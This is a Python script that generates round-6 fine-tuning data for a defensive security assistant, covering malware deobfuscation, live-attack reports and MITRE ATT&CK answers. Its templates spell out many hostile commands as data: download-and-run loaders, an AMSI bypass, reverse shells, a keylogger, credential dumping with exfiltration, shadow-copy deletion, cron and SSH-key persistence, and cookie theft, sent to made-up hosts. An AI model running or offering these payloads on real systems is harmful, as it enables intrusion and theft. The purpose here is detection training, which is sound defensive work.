#!/usr/bin/env python3
"""build_sft6.py — round-6 data: malware decoding, live-attack response and MITRE ATT&CK answers.

  python3 finetune/build_sft6.py SENTINEL_BIN DATA4_DIR OUT_DIR [N_DECODE N_GUARD N_ATTACK N_REPLAY]

Run from the repo root (needs corpus/attack/attack.txt from fetch_attack.py).

* decode: synthetic obfuscated one-liners (PowerShell -enc / gzip / deflate, bash base64, JS
  char codes, hex, XOR, URL encoding, reversed strings, embedded PE) built from templates with
  made-up domains and documentation/random IPs. The facts are produced by Sentinel's real
  decoder (the chat path), so training matches what the model sees at run time.
* guard: synthetic attack-guard reports in exactly the format guard.c prints.
* attack: questions about ATT&CK techniques answered from the real lookup's facts.
* replay: examples from round 4's data so CVE and coding skills stay.
Answers are written from the facts by templates; nothing comes from another LLM.
"""
import base64, gzip, json, os, random, re, subprocess, sys, zlib

SYS = ("You are Sentinel, a friendly, concise security assistant. Answer in clear modern English, "
       "in a few short sentences or a short list. To fix a vulnerability, tell the user to upgrade to a "
       "fixed version named in the facts or apply the listed action; never invent commands.")
FACTS_INTRO = " Use these facts from Sentinel's database; do not invent CVE ids, versions or dates:\n"
R = random.Random(6)


def ex(facts, q, a):
    s = SYS + (FACTS_INTRO + facts if facts else "")
    return {"messages": [{"role": "system", "content": s}, {"role": "user", "content": q}, {"role": "assistant", "content": a}]}


# ---------------------------------------------------------------- run Sentinel's chat for facts
def chat_facts(sentinel, lines, env_extra=None):
    """Feed lines to `sentinel --chat` with a dummy voice; return the facts block of each turn."""
    env = dict(os.environ, SLM_LLM_BIN="/bin/echo", SLM_LLM_MODEL="x", **(env_extra or {}))
    out = subprocess.run([sentinel, "--chat"], input="\n".join(lines) + "\n", capture_output=True, text=True, errors="replace",
                         env=env, timeout=3600).stdout
    res, cur = [], []
    for ln in out.split("\n")[1:]:
        if ln.startswith("  \u2502  "):
            cur.append(ln[5:])
        elif ln.startswith("Sentinel:"):
            res.append("\n".join(cur) + "\n" if cur else "")
            cur = []
    return res


# ---------------------------------------------------------------- decode samples
W1 = ["update", "cdn", "secure", "login", "sync", "cloud", "files", "api", "mail", "office", "win", "service", "data",
      "check", "verify", "account", "static", "img", "dl", "get", "support", "portal", "auth", "drive", "docs"]
W2 = ["check", "sync", "host", "srv", "node", "hub", "box", "zone", "net", "link", "store", "share", "web", "app", "online"]
TLD = ["xyz", "top", "ru", "info", "site", "online", "club", "biz", "cc", "pw", "io", "su", "shop", "icu", "live"]
FN = ["svc", "update", "winlog", "chrome_upd", "dllhost", "taskmgr", "rundll", "msupd", "agent", "kworker", "sysd", "x", "a", "p"]


def dom():
    return f"{R.choice(W1)}-{R.choice(W2)}.{R.choice(TLD)}" if R.random() < .6 else f"{R.choice(W1)}{R.choice(W2)}.{R.choice(TLD)}"


def ip():
    if R.random() < .5:
        return R.choice(["203.0.113.", "198.51.100.", "192.0.2."]) + str(R.randint(2, 250))
    while True:
        a = R.randint(11, 223)
        if a not in (127, 172, 192, 169, 100):
            return f"{a}.{R.randint(0, 255)}.{R.randint(0, 255)}.{R.randint(1, 254)}"


def url(ext=None):
    host = dom() if R.random() < .7 else ip()
    path = R.choice(["", "files/", "dl/", "static/", "wp-content/uploads/", "img/", "api/v1/"])
    return f"http{'s' if R.random() < .4 else ''}://{host}/{path}{R.choice(FN)}.{ext or R.choice(['ps1', 'exe', 'sh', 'txt', 'bin', 'dll', 'hta'])}"


def ps_payloads():
    f, t, u, port = R.choice(FN), R.choice(["Updater", "WinSvc", "OneDriveSync", "ChromeUpd", "SysCheck"]), R.choice(["svc_adm", "support1", "backup$", "helpdesk"]), R.choice([443, 4444, 8080, 1337, 9001])
    return [
        f"IEX (New-Object Net.WebClient).DownloadString('{url('ps1')}')",
        f"(New-Object Net.WebClient).DownloadFile('{url('exe')}',\"$env:TEMP\\{f}.exe\"); Start-Process \"$env:TEMP\\{f}.exe\"",
        f"Invoke-WebRequest -Uri {url('exe')} -OutFile $env:APPDATA\\{f}.exe; schtasks /create /tn {t} /tr $env:APPDATA\\{f}.exe /sc onlogon /f",
        f"Set-MpPreference -DisableRealtimeMonitoring $true; IEX(Invoke-WebRequest {url('ps1')} -UseBasicParsing).Content",
        f"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true); IEX(New-Object Net.WebClient).DownloadString('{url('ps1')}')",
        f"$c=New-Object Net.Sockets.TCPClient('{ip()}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([text.encoding]::ASCII).GetBytes($r),0,$r.Length)}}",
        "vssadmin delete shadows /all /quiet; wbadmin delete catalog -quiet; bcdedit /set {default} recoveryenabled No",
        f"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {t} /d \"powershell -w hidden -c IEX(iwr {url('ps1')})\" /f",
        f"Add-MpPreference -ExclusionPath C:\\Users\\Public; Invoke-WebRequest {url('exe')} -OutFile C:\\Users\\Public\\{f}.exe; C:\\Users\\Public\\{f}.exe",
        f"[Reflection.Assembly]::Load((New-Object Net.WebClient).DownloadData('{url('bin')}')).EntryPoint.Invoke($null,$null)",
        f"net user {u} P@ssw0rd2024! /add; net localgroup administrators {u} /add",
        f"Invoke-Mimikatz -Command 'sekurlsa::logonpasswords' | Out-File C:\\Users\\Public\\{f}.txt; Invoke-WebRequest {url('php')} -Method POST -InFile C:\\Users\\Public\\{f}.txt",
        f"wevtutil cl Security; wevtutil cl System; Remove-Item (Get-PSReadlineOption).HistorySavePath",
        f"Start-BitsTransfer -Source {url('exe')} -Destination $env:TEMP\\{f}.exe; rundll32.exe $env:TEMP\\{f}.exe,Start",
        f"mshta {url('hta')}",
        f"$k=Add-Type -MemberDefinition '[DllImport(\"user32.dll\")] public static extern short GetAsyncKeyState(int k);' -Name K -PassThru; while(1){{1..254|%{{if($k::GetAsyncKeyState($_) -eq -32767){{Add-Content $env:TEMP\\k.log ([char]$_)}}}}}}",
    ]


def sh_payloads():
    f, port = R.choice(FN), R.choice([443, 4444, 8080, 1337, 9001, 53])
    return [
        f"curl -s {url('sh')} | bash",
        f"wget -q {url('bin')} -O /tmp/{f}; chmod +x /tmp/{f}; /tmp/{f}",
        f"bash -i >& /dev/tcp/{ip()}/{port} 0>&1",
        f"(crontab -l; echo \"*/10 * * * * curl -fsSL {url('sh')} | sh\") | crontab -",
        f"echo 'ssh-rsa AAAAB3NzaC1yc2E{R.randint(10**8, 10**9)}x attacker@kali' >> ~/.ssh/authorized_keys",
        f"curl -s {url('bin')} -o /dev/shm/.{f} && chmod +x /dev/shm/.{f} && /dev/shm/.{f} --donate-level 1 -o stratum+tcp://{dom()}:3333",
        f"echo /usr/lib/lib{f}.so > /etc/ld.so.preload",
        f"useradd -o -u 0 -g 0 {R.choice(['sysadm', 'backup2', 'nobody1'])}; history -c",
        f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip()}\",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call([\"/bin/sh\",\"-i\"])'",
        f"nc -e /bin/sh {ip()} {port}",
    ]


def js_payloads():
    return [
        f"document.location=\"{url('php')}\"",
        f"var x=new ActiveXObject(\"WScript.Shell\");x.Run(\"powershell -w hidden -c IEX(iwr {url('ps1')})\")",
        f"new Image().src=\"{url('php')}?c=\"+document.cookie",
        f"var s=document.createElement('script');s.src='{url('js')}';document.body.appendChild(s)",
    ]


BENIGN = [
    "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5",
    "Get-ChildItem C:\\Logs -Filter *.log | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-30) } | Remove-Item",
    "Write-Host 'Backup finished at' (Get-Date)",
    "echo 'hello world'",
    "tar -czf backup-$(date +%F).tar.gz /home/user/documents",
    "df -h; free -m; uptime",
    "console.log('page loaded'); document.title='Dashboard'",
    "{\"user\":\"alice\",\"role\":\"viewer\",\"theme\":\"dark\"}",
    "The quick brown fox jumps over the lazy dog",
    "username=alice&remember=true&lang=en",
    "Get-Service | Where-Object {$_.Status -eq 'Running'}",
    "systemctl status nginx",
]


def b64(s, enc="utf-8"):
    return base64.b64encode(s.encode(enc)).decode()


def wrap(payload, kind):
    """Obfuscate a payload one way. Returns (line, kind)."""
    if kind == "ps_enc":
        flag = R.choice(["-enc", "-e", "-EncodedCommand", "-NoP -NonI -W Hidden -Exec Bypass -Enc", "-nop -w hidden -enc"])
        return f"powershell {flag} {b64(payload, 'utf-16-le')}"
    if kind == "ps_gzip":
        z = base64.b64encode(gzip.compress(payload.encode())).decode()
        return ("IEX(New-Object IO.StreamReader(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('"
                + z + "'),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()")
    if kind == "ps_deflate":
        c = zlib.compressobj(9, zlib.DEFLATED, -15)
        z = base64.b64encode(c.compress(payload.encode()) + c.flush()).decode()
        return ("sal a New-Object;iex(a IO.StreamReader((a IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('"
                + z + "'),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()")
    if kind == "sh_b64":
        return R.choice([f"echo {b64(payload)} | base64 -d | bash", f"echo {b64(payload)}|base64 -d|sh",
                         f"bash -c \"$(echo {b64(payload)} | base64 --decode)\""])
    if kind == "py_b64":
        return f"python3 -c \"exec(__import__('base64').b64decode('{b64(payload)}'))\""
    if kind == "js_charcode":
        return "eval(String.fromCharCode(" + ",".join(str(ord(c)) for c in payload) + "))"
    if kind == "js_atob":
        return f"eval(atob(\"{b64(payload)}\"))"
    if kind == "hex":
        return "var p=\"" + "".join("\\x%02x" % ord(c) for c in payload) + "\";eval(p)"
    if kind == "xor":
        k = R.randint(1, 255)
        while k in (0x20,):
            k = R.randint(1, 255)
        d = base64.b64encode(bytes(ord(c) ^ k for c in payload)).decode()
        return f"$k=0x{k:02x}; $d=[Convert]::FromBase64String(\"{d}\"); $s=-join($d|%{{[char]($_ -bxor $k)}}); IEX $s"
    if kind == "url":
        return "".join("%%%02X" % ord(c) for c in payload)
    if kind == "reverse":
        return f"$s='{payload[::-1]}'; IEX ($s[-1..-($s.Length)] -join '')"
    if kind == "vbs":
        return f"CreateObject(\"WScript.Shell\").Run \"powershell -w hidden -enc {b64(payload, 'utf-16-le')}\", 0"
    return payload


def pe_sample():
    body = b"MZ\x90\x00\x03\x00\x00\x00" + bytes(R.randint(0, 255) for _ in range(R.randint(120, 400)))
    body += b"This program cannot be run in DOS mode.\x00" + url().encode() + b"\x00" + R.choice([b"VirtualAlloc", b"CreateRemoteThread", b"GetAsyncKeyState", b"InternetOpenUrlA"])
    f = R.choice(FN)
    return f"$b=[Convert]::FromBase64String('{base64.b64encode(body).decode()}'); [IO.File]::WriteAllBytes(\"$env:TEMP\\{f}.exe\",$b); Start-Process \"$env:TEMP\\{f}.exe\""


def decode_sample():
    r = R.random()
    if r < .1:
        p = R.choice(BENIGN)
        kind = R.choice(["ps_enc", "sh_b64", "js_atob", "py_b64", "url"])
        return wrap(p, kind), False
    if r < .16:
        return pe_sample(), True
    fam = R.random()
    if fam < .5:
        p = R.choice(ps_payloads())
        kinds = ["ps_enc", "ps_enc", "ps_gzip", "ps_deflate", "xor", "reverse", "vbs", "plain"]
    elif fam < .85:
        p = R.choice(sh_payloads())
        kinds = ["sh_b64", "sh_b64", "py_b64", "plain", "url"]
    else:
        p = R.choice(js_payloads())
        kinds = ["js_charcode", "js_atob", "hex", "url"]
    k = R.choice(kinds)
    line = wrap(p, k)
    if k in ("ps_gzip", "ps_deflate", "js_atob") and R.random() < .35:     # a second layer
        line = wrap(line, "ps_enc" if k.startswith("ps") else "js_charcode")
    return line, True


DQ = ["decode this: {x}", "What does this do? {x}", "Is this malicious? {x}", "I found this in a scheduled task, what is it? {x}",
      "Can you deobfuscate this: {x}", "analyze this: {x}", "My antivirus flagged this command, is it bad? decode: {x}",
      "decode {x}", "Found in an email attachment, what does this do? {x}", "{x}"]

SEVERE = ("T1059.004", "T1490", "T1486", "T1003", "T1562.001", "T1055", "T1496", "T1053", "T1547.001", "T1218", "T1620",
          "T1136", "T1574.006", "T1098.004", "T1056.001", "T1070", "T1095", "T1105", "T1197")


def parse_decode(facts):
    lines = facts.split("\n")
    layers = [re.match(r"layer \d+: (.*) -> (\d+) bytes", l).group(1) for l in lines if re.match(r"layer \d+: ", l)]
    sha = next((l.split(": ")[1] for l in lines if l.startswith("payload sha256: ")), "")
    sec = None; dec = []; iocs = []; beh = []
    for l in lines:
        if l == "decoded:":
            sec = "d"; continue
        if l == "indicators:":
            sec = "i"; continue
        if l.startswith("behaviour (MITRE ATT&CK):"):
            sec = "b"; continue
        if l.startswith("block:") or l.startswith("[malware decoder]") or l.startswith("layer ") or l.startswith("payload sha256"):
            if sec == "d" and l.startswith("block:"):
                pass
            sec = None if not l.startswith("layer ") else sec
            continue
        if sec == "d":
            dec.append(l)
        elif sec == "i" and l.startswith("  "):
            k, v = l.strip().split(": ", 1)
            iocs.append((k, v))
        elif sec == "b" and l.startswith("  "):
            m = re.match(r"\s+(T[\d.]+) ([^:]+): (.*?)\. Mitigation: (.*)", l)
            if m:
                beh.append(m.groups())
    return layers, sha, "\n".join(dec).strip(), iocs, beh


def decode_answer(facts, malicious_hint):
    layers, sha, dec, iocs, beh = parse_decode(facts)
    severe = [b for b in beh if b[0].startswith(SEVERE)]
    bad_iocs = [v for k, v in iocs if k in ("URL", "domain", "IP")]
    if severe or sha:
        verdict = R.choice(["This is malicious.", "This is malware.", "Yes, this is malicious."])
    elif beh or bad_iocs:
        verdict = R.choice(["This looks suspicious.", "This is suspicious."])
    else:
        verdict = "This looks harmless."
    out = [verdict]
    if layers:
        chain = ", then ".join(layers)
        out[0] += f" Sentinel removed {len(layers)} layer{'s' if len(layers) > 1 else ''} of encoding ({chain})."
    if sha:
        out.append(f"It hides a Windows program (SHA-256 {sha}). Don't run it; look the hash up on a malware scanner.")
    elif dec and layers:
        d = dec if len(dec) <= 320 else dec[:320] + " ..."
        out.append("Decoded, it reads:\n```\n" + d + "\n```")
    if beh:
        out.append("What it does:\n" + "\n".join(f"- {w[0].upper() + w[1:]} ({i})" for i, n, w, fx in beh[:6]))
    elif verdict == "This looks harmless.":
        out.append("Nothing in it downloads files, hides itself, changes security settings or connects out to an attacker.")
    if bad_iocs:
        out.append("Indicators to block: " + ", ".join(bad_iocs[:5]) + ".")
    fixes = []
    for i, n, w, fx in beh:
        if fx not in fixes:
            fixes.append(fx)
    if severe:
        fixes.insert(0, "If this ran on a machine, disconnect it from the network and check it for the changes listed above.")
    if bad_iocs:
        fixes.append("Block the indicators at your firewall and DNS, and search your logs for them to find other infected machines.")
    if fixes:
        out.append("What to do:\n" + "\n".join(f"- {f}" for f in fixes[:4]))
    return "\n\n".join(out)


# ---------------------------------------------------------------- guard reports
def guard_report():
    """A synthetic report in guard.c's exact format, plus the findings for the answer."""
    root = R.random() < .85
    n = R.choice([0, 0, 1, 1, 1, 2, 2, 3, 4])
    F = []
    kinds = ["ssh", "ssh_ok", "ssh_priv", "revsh", "miner", "tmp", "memfd", "net", "cron", "preload", "uid0", "keys"]
    for _ in range(n):
        k = R.choice(kinds)
        pid = R.randint(300, 65000)
        if k in ("ssh", "ssh_ok"):
            a, c = ip(), R.randint(8, 3000)
            users = ", ".join(R.sample(["root", "admin", "ubuntu", "test", "oracle", "pi", "user", "git", "postgres", "ftp"], R.randint(1, 4)))
            ok = k == "ssh_ok"
            F.append(dict(k=k, sev=2 if ok or c >= 50 else 1, id="T1110", title="SSH brute force that SUCCEEDED" if ok else "SSH brute force",
                          detail=f"{c} failed logins from {a} (users tried: {users})" + ("; then a login from that address was ACCEPTED - treat the account as compromised" if ok else ""),
                          resp=f"block {a} in the firewall (in and out)", ip=a, n=c))
        elif k == "ssh_priv":
            a, c = f"192.168.{R.randint(0, 5)}.{R.randint(2, 250)}", R.randint(8, 40)
            F.append(dict(k=k, sev=1, id="T1110", title="SSH brute force", detail=f"{c} failed logins from {a} (users tried: root)",
                          resp=f"not blocking {a} (private, loopback or your own session); investigate by hand", ip=a, n=c))
        elif k == "revsh":
            a, port = ip(), R.choice([4444, 443, 9001, 1337, 53])
            cmd = R.choice([f"bash -i >& /dev/tcp/{a}/{port} 0>&1", f"sh -c bash -i >& /dev/tcp/{a}/{port} 0>&1"])
            exe = R.choice(["/usr/bin/bash", "/usr/bin/dash"])
            F.append(dict(k=k, sev=2, id="T1059.004", title="reverse shell", detail=f"PID {pid}  {exe}  ({cmd})", resp=f"kill PID {pid}, block {a}", ip=a, pid=pid))
        elif k == "miner":
            exe = R.choice([f"/tmp/.{R.choice(FN)}", "/usr/bin/xmrig", f"/dev/shm/.{R.choice(FN)} (deleted)", f"/var/tmp/{R.choice(FN)}"])
            cmd = f"{exe.split(' ')[0]} -o stratum+tcp://{dom()}:3333 --donate-level 1"
            tmp = exe.startswith(("/tmp/", "/dev/shm/", "/var/tmp/"))
            F.append(dict(k=k, sev=2, id="T1496", title="crypto-miner", detail=f"PID {pid}  {exe}  ({cmd})",
                          resp=f"kill PID {pid}" + (f", keep a copy in quarantine and remove {exe}" if tmp else ""), pid=pid, exe=exe))
        elif k == "tmp":
            exe = R.choice(["/tmp/", "/dev/shm/", "/var/tmp/"]) + R.choice(["kworkerx", ".x", "sysupd", "dbus-daemon", ".cache/a", "httpd"])
            deleted = R.random() < .3
            e2 = exe + (" (deleted)" if deleted else "")
            F.append(dict(k=k, sev=2 if deleted else 1, id="T1036", title="program running from a temp folder", detail=f"PID {pid}  {e2}  ({exe})",
                          resp=f"kill PID {pid}, keep a copy in quarantine and remove {e2}", pid=pid, exe=exe))
        elif k == "memfd":
            name = R.choice(["x", "payload", "sbx-telemetry-collector", "runtime", "agent"])
            F.append(dict(k=k, sev=1, id="T1620", title="program running only from memory", detail=f"PID {pid}  /memfd:{name} (deleted)  ({name})",
                          resp="investigate by hand", pid=pid, name=name))
        elif k == "net":
            a, port = ip(), R.choice([4444, 1337, 3333, 14444, 6667, 9001, 31337])
            exe = R.choice(["/usr/bin/python3", "/tmp/.x", "/usr/bin/nc", "?"])
            F.append(dict(k=k, sev=2 if port in (3333, 14444) else 1, id="T1571", title="connection to a typical attacker port",
                          detail=f"{a}:{port}  (PID {pid} {exe})", resp=f"block {a} in the firewall (in and out) and kill the process", ip=a, port=port, pid=pid))
        elif k == "cron":
            f = R.choice(["/etc/crontab", "/etc/cron.d/sysupdate", "/var/spool/cron/crontabs/root", "/var/spool/cron/crontabs/www-data"])
            line = R.choice([f"*/5 * * * * root curl -fsSL {url('sh')} | sh", f"@reboot wget -q -O- {url('sh')} | bash",
                             f"*/10 * * * * echo {b64('curl ' + url('sh') + ' | sh')} | base64 -d | bash"])
            F.append(dict(k=k, sev=2, id="T1053.003", title="malicious cron job", detail=f"{f}: {line}", resp=f"back up {f} and comment out the line", file=f))
        elif k == "preload":
            lib = f"/usr/lib/lib{R.choice(FN)}.so"
            F.append(dict(k=k, sev=2, id="T1574.006", title="library injected into every program",
                          detail=f"/etc/ld.so.preload loads {lib} (rootkits use this; empty the file unless you set it)", resp="investigate by hand", lib=lib))
        elif k == "uid0":
            nm = R.choice(["sysadm", "backup2", "nobody1", "toor", "support"])
            F.append(dict(k=k, sev=2, id="T1136", title="extra administrator (UID 0) account",
                          detail=f"account '{nm}' has UID 0 (full root rights); remove it unless you created it", resp="investigate by hand", name=nm))
        elif k == "keys":
            f = R.choice(["/root/.ssh/authorized_keys", f"/home/{R.choice(['ubuntu', 'pi', 'deploy', 'alice'])}/.ssh/authorized_keys"])
            F.append(dict(k=k, sev=1, id="T1098.004", title="SSH keys changed in the last 24 hours",
                          detail=f"{f} was modified recently; check every key in it is yours", resp="investigate by hand", file=f))
    sevn = ["INFO", "WARNING", "CRITICAL"]
    rep = f"[attack guard] {len(F)} finding{'' if len(F) == 1 else 's'}{'' if root else ' (not root: some processes and logs were not visible)'}\n"
    ordered = [f for s in (2, 1, 0) for f in F if f["sev"] == s]
    for f in ordered:
        rep += f"{sevn[f['sev']]} {f['id']} {f['title']}: {f['detail']}\n  response: {f['resp']}\n"
    if not F:
        rep += "no signs of an attack in progress (SSH log, processes, connections, cron, preload, accounts)\n"
    return rep, ordered, root


def guard_answer(F, root):
    if not F:
        a = ("No signs of an attack in progress. Sentinel checked the SSH log, running processes, network connections, "
             "cron jobs, /etc/ld.so.preload and user accounts.")
        if not root:
            a += " It wasn't running as root, so some processes and logs were hidden; run `sudo ./sentinel --guard` for a full check."
        else:
            a += " To keep watching, run `sudo ./sentinel --guard --watch 60`."
        return a
    crit = any(f["sev"] == 2 for f in F)
    out = ["Yes, there are signs of an active attack on this machine:" if crit else "Sentinel found suspicious activity worth checking:"]
    bl = []
    for f in F:
        k = f["k"]
        if k == "ssh_ok":
            bl.append(f"- **SSH brute force that worked** ({f['id']}): {f['n']} failed logins from {f['ip']}, then a successful login from the same address. Treat that account as compromised.")
        elif k == "ssh":
            bl.append(f"- **SSH password guessing** ({f['id']}): {f['n']} failed logins from {f['ip']}.")
        elif k == "ssh_priv":
            bl.append(f"- **SSH password guessing from your own network** ({f['id']}): {f['n']} failed logins from {f['ip']}. Sentinel won't block a local address; find which device that is.")
        elif k == "revsh":
            bl.append(f"- **Reverse shell** ({f['id']}): process {f['pid']} is giving someone at {f['ip']} remote control of this machine.")
        elif k == "miner":
            bl.append(f"- **Crypto-miner** ({f['id']}): process {f['pid']} ({f['exe']}) is mining cryptocurrency with your CPU.")
        elif k == "tmp":
            bl.append(f"- **Program running from a temp folder** ({f['id']}): {f['exe']} (PID {f['pid']}). Malware often hides in /tmp and /dev/shm.")
        elif k == "memfd":
            bl.append(f"- **Program running only from memory** ({f['id']}): PID {f['pid']} ({f['name']}). Some legitimate tools do this too, so check what it is before you act.")
        elif k == "net":
            bl.append(f"- **Connection to an attacker-style port** ({f['id']}): {f['ip']}:{f['port']} from PID {f['pid']}.")
        elif k == "cron":
            bl.append(f"- **Malicious cron job** ({f['id']}) in {f['file']}: it downloads and runs code every time it fires.")
        elif k == "preload":
            bl.append(f"- **Library forced into every program** ({f['id']}) through /etc/ld.so.preload ({f['lib']}). Rootkits do this.")
        elif k == "uid0":
            bl.append(f"- **Extra administrator account** ({f['id']}): '{f['name']}' has full root rights.")
        elif k == "keys":
            bl.append(f"- **SSH keys changed** ({f['id']}) in {f['file']} in the last day. Make sure every key there is yours.")
    out.append("\n".join(bl))
    acts = [f["resp"] for f in F if not f["resp"].startswith(("investigate", "not blocking"))]
    if acts:
        out.append("To stop it, run `sudo ./sentinel --guard --apply`. It asks before each step and will:\n" + "\n".join(f"- {a[0].upper() + a[1:]}" for a in acts))
    tips = []
    ks = {f["k"] for f in F}
    if "ssh_ok" in ks:
        tips.append("Change that account's password, remove any SSH keys you don't recognise, and run `last` to see what the attacker did.")
    if ks & {"ssh", "ssh_ok", "ssh_priv"}:
        tips.append("Turn off SSH password logins (`PasswordAuthentication no`) and use keys; fail2ban blocks repeat guessing.")
    if ks & {"revsh", "miner", "tmp", "net"}:
        tips.append("Then find how the attacker got in: check web server logs, recently changed files and new user accounts.")
    if ks & {"cron"}:
        tips.append("Check every user's crontab, not only this one.")
    if ks & {"preload", "uid0"}:
        tips.append("A rootkit or extra admin account means the whole system can't be trusted; the safest fix is to rebuild it from clean media.")
    if not root:
        tips.append("Sentinel wasn't running as root, so run `sudo ./sentinel --guard` to see everything.")
    if tips:
        out.append("Also:\n" + "\n".join(f"- {t}" for t in tips[:3]))
    return "\n\n".join(out)


GQ = ["Is my server under attack?", "Am I being attacked right now?", "Check my system for intrusions.", "Am I hacked?",
      "Has my server been compromised?", "Is someone brute force attacking my SSH?", "Scan my server for anything suspicious.",
      "Is there anything suspicious running on this machine?", "check my server", "I think I've been hacked, can you check?",
      "Is there an intruder on this box?", "Check this machine for a live attack.", "My server is slow, am I hacked?"]


# ---------------------------------------------------------------- ATT&CK questions
def attack_entries(path="corpus/attack/attack.txt"):
    ents = []
    for e in open(path).read().strip().split("\n\n"):
        ls = e.split("\n")
        m = re.match(r"(T\d{4}(?:\.\d{3})?) (.*)", ls[0])
        if not m:
            continue
        tac = ls[1][8:] if ls[1].startswith("Tactic: ") else ""
        desc = next((l for l in ls[2:] if not l.startswith(("Mitigation: ", "Detection: "))), "")
        mits = [l[12:] for l in ls if l.startswith("Mitigation: ")]
        ents.append(dict(id=m.group(1), name=m.group(2), tac=tac, desc=desc, mits=mits))
    return ents


AQ_ID = ["What is {id}?", "Explain {id}.", "How do I mitigate {id}?", "What is MITRE technique {id} and how do I stop it?"]
AQ_NAME = ["How do I defend against {n}?", "How do I prevent {n}?", "How do I detect {n}?", "What are the mitigations for {n}?",
           "How do I protect against {n}?"]
ALIAS_Q = ["How do I protect against ransomware?", "How do I stop keyloggers?", "How do I defend against phishing?",
           "How do I prevent crypto mining malware?", "How do I stop brute force attacks?", "How do I defend against password spraying?",
           "How do I detect a reverse shell?", "How do I defend against Mimikatz?", "How do I detect a rootkit?",
           "How do I mitigate DDoS attacks?", "How do I prevent SQL injection attacks on my site?", "How do I detect a web shell?",
           "How do I defend against supply chain attacks?", "How do I stop data exfiltration?", "How do I prevent drive-by downloads?",
           "How do I stop USB malware?", "How do I detect DNS tunneling?", "How do I stop malicious macros?",
           "How do I prevent privilege escalation?", "How do I secure RDP against attacks?", "How do I mitigate pass the hash?",
           "How do I defend against Kerberoasting?", "How do I detect lateral movement?", "How do I stop ransomware deleting shadow copies?",
           "How do I prevent session hijacking?", "How do I defend against spearphishing?"]


def parse_attack_facts(facts):
    ents = []
    for blk in re.split(r"\n\n", facts.strip()):
        ls = [l for l in blk.split("\n") if l and not l.startswith("[MITRE ATT&CK]")]
        if not ls:
            continue
        m = re.match(r"(T\d{4}(?:\.\d{3})?) (.*)", ls[0])
        if not m:
            continue
        ents.append(dict(id=m.group(1), name=m.group(2), tac=ls[1][8:] if len(ls) > 1 and ls[1].startswith("Tactic: ") else "",
                         desc=next((l for l in ls[2:] if not l.startswith(("Mitigation: ", "Detection: "))), ""),
                         mits=[l[12:] for l in ls if l.startswith("Mitigation: ")]))
    return ents


def attack_answer(facts):
    E = parse_attack_facts(facts)
    if not E:
        return None
    e = E[0]
    desc = re.sub(r"^Adversaries may", "Attackers may", e["desc"])
    desc = re.sub(r"\bAdversaries\b", "Attackers", desc).replace("adversaries", "attackers").replace("adversary", "attacker")
    tac = e["tac"].replace("-", " ").replace(",  ", ", ")
    out = [f"{e['id']} ({e['name']}) is a MITRE ATT&CK technique{(' used for ' + tac) if tac else ''}. {desc}"]
    if e["mits"]:
        lines = []
        for m in e["mits"][:4]:
            mm = re.match(r"(M\d{4}) ([^:]+): (.*)", m)
            if mm:
                txt = mm.group(3).strip() or "see MITRE's guidance for this mitigation."
                lines.append(f"- **{mm.group(2)}** ({mm.group(1)}): {txt}")
        out.append("How to defend against it (MITRE's mitigations):\n" + "\n".join(lines))
    else:
        out.append("MITRE lists no configuration that prevents it, because it abuses normal system features. Focus on detection: "
                   "log the activity it relies on and alert on unusual use.")
    if len(E) > 1:
        out.append(f"Related: {E[1]['id']} ({E[1]['name']}).")
    return "\n\n".join(out)


# ---------------------------------------------------------------- main
def main():
    sentinel, data4, outd = sys.argv[1:4]
    nd, ng, na, nr = [int(x) for x in sys.argv[4:8]] if len(sys.argv) >= 8 else (750, 450, 450, 900)
    os.makedirs(outd, exist_ok=True)
    exs = []
    # decode
    samples = [decode_sample() for _ in range(nd)]
    qs = [R.choice(DQ).format(x=s) for s, _ in samples]
    facts = chat_facts(sentinel, qs)
    kept = 0
    for q, (s, mal), f in zip(qs, samples, facts):
        if not f.startswith("[malware decoder]"):
            continue
        exs.append(("decode", ex(f, q, decode_answer(f, mal)))); kept += 1
    print(f"decode: {kept}/{nd} reached the decoder")
    # guard
    for _ in range(ng):
        rep, F, root = guard_report()
        exs.append(("guard", ex(rep, R.choice(GQ), guard_answer(F, root))))
    # ATT&CK
    ents = attack_entries()
    aq = ALIAS_Q[:]
    for e in R.sample(ents, min(na - len(ALIAS_Q), len(ents))):
        if R.random() < .4:
            aq.append(R.choice(AQ_ID).format(id=e["id"]))
        else:
            n = e["name"].split(": ")[-1]
            aq.append(R.choice(AQ_NAME).format(n=n if any(w.isupper() and len(w) > 1 for w in n.split()) else n.lower()))
    facts = chat_facts(sentinel, aq)
    kept = 0
    for q, f in zip(aq, facts):
        if not f.startswith("[MITRE ATT&CK]"):
            continue
        a = attack_answer(f)
        if a:
            exs.append(("attack", ex(f.rstrip("\n") + ("\n" if f.count("\n\n") == 0 else ""), q, a))); kept += 1
    print(f"attack: {kept}/{len(aq)} found a technique")
    # replay
    old = [json.loads(l) for l in open(os.path.join(data4, "train.jsonl"))]
    for o in R.sample(old, min(nr, len(old))):
        exs.append(("replay", o))
    R.shuffle(exs)
    ev = [e for _, e in exs[:100]]
    tr = [e for _, e in exs[100:]]
    with open(os.path.join(outd, "train.jsonl"), "w") as f:
        for e in tr:
            f.write(json.dumps(e) + "\n")
    with open(os.path.join(outd, "eval.jsonl"), "w") as f:
        for e in ev:
            f.write(json.dumps(e) + "\n")
    from collections import Counter
    print(len(exs), "examples:", dict(Counter(k for k, _ in exs)))


if __name__ == "__main__":
    main()
